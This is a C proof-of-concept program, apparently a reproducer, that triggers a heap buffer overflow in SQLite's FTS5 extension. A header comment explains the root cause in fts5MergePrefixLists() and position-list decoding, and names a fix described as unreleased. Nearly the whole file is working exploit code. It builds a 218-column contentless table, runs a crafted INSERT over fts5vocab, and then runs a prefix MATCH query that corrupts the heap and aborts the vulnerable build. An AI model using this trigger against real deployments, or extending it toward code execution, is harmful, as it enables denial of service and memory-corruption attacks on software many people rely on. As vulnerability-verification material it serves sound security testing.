/*
 * FtsMergeOverrun -- SQLite FTS5 heap buffer overflow in fts5MergePrefixLists()
 *
 * Root cause (real SQLite, unreleased fix 2e21a28e8d, 2026-12-16):
 *   1. fts5SegIterNext_None()/fts5SegIterNext() do not clear p->bDelete after
 *      sqlite3Fts5HashScanNext() finalizes a pending hash position-list. When a
 *      single INSERT statement scans an fts5vocab instance while deleting and
 *      re-inserting the same rowid, delete and insert postings are interleaved
 *      and many position lists are emitted ending in a bare column marker
 *      (0x01) with no following position.
 *   2. sqlite3Fts5PoslistNext64() (ext/fts5/fts5_buffer.c) only checks
 *      iVal<2 when decoding a column marker; it does not check that the varint
 *      decode stayed inside the position list (i>n). The decoder therefore
 *      consumes the next entry's rowid-delta/size varints as an extra
 *      position, once per row.
 *   3. A prefix MATCH query ('a*') merges the doclists in
 *      fts5MergePrefixLists(), whose output buffer was sized assuming at most
 *      one extra 10-byte position per input list for the WHOLE merge. The
 *      per-row expansion is cumulative, so fts5BufferSafeAppendVarint/Blob
 *      writes past the heap allocation -> heap corruption (SIGABRT).
 *
 * The SQL below is SQLite's own regression test 12 from ext/fts5/fts5secure.test
 * (added with fix 2e21a28e8d), driven through the real SQLite C API.
 *
 * VULNERABLE (3.55.0): the prefix query corrupts the glibc heap and aborts
 *   with "free(): corrupted unsorted chunks" (SIGABRT, rc=134).
 * FIXED (3.55.0 + 2e21a28e8d): returns count 219 cleanly.
 */
#include "sqlite3.h"
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>

typedef struct {
  char *p;
  size_t n, cap;
} Buf;

static void badd(Buf *b, const char *s) {
  size_t k = strlen(s);
  if (b->n + k + 1 > b->cap) {
    size_t nc = b->cap ? b->cap * 2 : 65536;
    while (nc < b->n + k + 1) nc *= 2;
    char *np = realloc(b->p, nc);
    if (!np) { fprintf(stderr, "oom\n"); exit(2); }
    b->p = np; b->cap = nc;
  }
  memcpy(b->p + b->n, s, k);
  b->n += k;
  b->p[b->n] = 0;
}

static void bprintf(Buf *b, const char *fmt, ...) {
  char tmp[131072];
  va_list ap;
  va_start(ap, fmt);
  vsnprintf(tmp, sizeof(tmp), fmt, ap);
  va_end(ap);
  badd(b, tmp);
}

static int exec_sql(sqlite3 *db, const char *sql, const char *stage) {
  char *err = NULL;
  int rc = sqlite3_exec(db, sql, NULL, NULL, &err);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "[!] %s failed rc=%d: %s\n", stage, rc, err ? err : "");
    sqlite3_free(err);
    return rc;
  }
  printf("[+] %s ok\n", stage);
  fflush(stdout);
  return SQLITE_OK;
}

static int count_cb(void *arg, int ncol, char **vals, char **names) {
  (void)ncol; (void)names;
  if (vals && vals[0]) *(long long *)arg = atoll(vals[0]);
  return 0;
}

int main(void) {
  const int n = 216;
  sqlite3 *db = NULL;
  Buf tabledef = {0}, colnames = {0}, rows = {0}, extra = {0}, sql = {0};
  char *err = NULL;
  int rc;

  for (int i = 0; i < n; i++) {
    bprintf(&colnames, "%sc%d", i ? "," : "", i);
    bprintf(&tabledef, "%sc%d", i ? "," : "", i);
    bprintf(&rows, "%s(%lld,'ab')", i ? "," : "", 5LL + (long long)i * (i + 1) / 2);
    if (i >= 1) {
      int sz = 64 + (i == n - 1 ? 1 : 0);
      bprintf(&extra,
        "%sCASE WHEN dr.i=2 AND vv.term='aa' THEN "
        "replace(hex(zeroblob(126)),'00','x ')||"
        "replace(hex(zeroblob(%d)),'00','aa ') END",
        i > 1 ? "," : "", sz);
    }
  }
  badd(&tabledef, ",pad,last");

  rc = sqlite3_open(":memory:", &db);
  if (rc != SQLITE_OK) { fprintf(stderr, "open: %s\n", sqlite3_errmsg(db)); return 2; }

  bprintf(&sql, "CREATE VIRTUAL TABLE ft USING fts5(%s,content='');", tabledef.p);
  if (exec_sql(db, sql.p, "create contentless 218-column fts5 table")) return 1;

  sql.n = 0; sql.p[0] = 0;
  badd(&sql, "INSERT INTO ft(rowid,c0) VALUES(3,'aa'),(4,'zz');");
  if (exec_sql(db, sql.p, "insert seed rows")) return 1;

  sql.n = 0; sql.p[0] = 0;
  bprintf(&sql, "INSERT INTO ft(rowid,last) VALUES %s;", rows.p);
  if (exec_sql(db, sql.p, "insert 216 column rows")) return 1;

  sql.n = 0; sql.p[0] = 0;
  badd(&sql, "INSERT INTO ft(rowid,c0) VALUES(1000000,replace(hex(zeroblob(270)),'00','ab '));"
             "CREATE VIRTUAL TABLE vv USING fts5vocab(ft,instance);"
             "CREATE TABLE dr(i INTEGER PRIMARY KEY,low TEXT);"
             "INSERT INTO dr VALUES(1,'zz'),(2,'a');");
  if (exec_sql(db, sql.p, "setup fts5vocab + driver table")) return 1;

  /* The crafted single INSERT: while fts5vocab scans ft (advancing terms),
   * it deletes and re-inserts rowid 3, leaving bare-column-marker position
   * lists from the stale bDelete flag. */
  sql.n = sql.p[0] = 0;
  bprintf(&sql,
    "BEGIN;"
    "INSERT INTO ft(rowid,ft,%s) "
    "SELECT CASE WHEN dr.i=1 THEN 2 ELSE 3 END,"
    "CASE WHEN dr.i=2 AND vv.term='a0' THEN 'delete' END,"
    "CASE WHEN dr.i=1 THEN 'a0 aa' WHEN vv.term='a0' THEN 'aa' "
    "ELSE 'aa '||replace(hex(zeroblob(125)),'00','x ')||'aa '||"
    "replace(hex(zeroblob(63)),'00','aa ') END,"
    "%s FROM dr CROSS JOIN vv WHERE vv.term>=dr.low LIMIT 3;"
    "COMMIT;",
    colnames.p, extra.p);
  printf("[*] executing crafted INSERT ... SELECT over fts5vocab (%zu bytes)\n", sql.n);
  fflush(stdout);
  rc = sqlite3_exec(db, sql.p, NULL, NULL, &err);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "[!] crafted INSERT failed rc=%d: %s\n", rc, err ? err : "");
    sqlite3_free(err);
    return 1;
  }
  printf("[+] crafted INSERT + COMMIT ok\n");
  fflush(stdout);

  /* Prefix query: merges the malformed doclists in fts5MergePrefixLists().
   * Vulnerable build corrupts the heap here (abort on free()/malloc()). */
  {
    sqlite3_stmt *st = NULL;
    long long cnt = -1;
    const char *q = "SELECT count(*) FROM ft('a*');";
    printf("[*] running prefix MATCH query: %s\n", q);
    fflush(stdout);
    rc = sqlite3_prepare_v2(db, q, -1, &st, NULL);
    if (rc == SQLITE_OK) {
      while ((rc = sqlite3_step(st)) == SQLITE_ROW) {
        cnt = sqlite3_column_int64(st, 0);
      }
    }
    if (st) sqlite3_finalize(st);
    if (rc != SQLITE_DONE) {
      fprintf(stderr, "[!] query rc=%d: %s\n", rc, sqlite3_errmsg(db));
      return 1;
    }
    printf("RESULT_COUNT=%lld\n", cnt);
  }
  sqlite3_close(db);
  return 0;
}
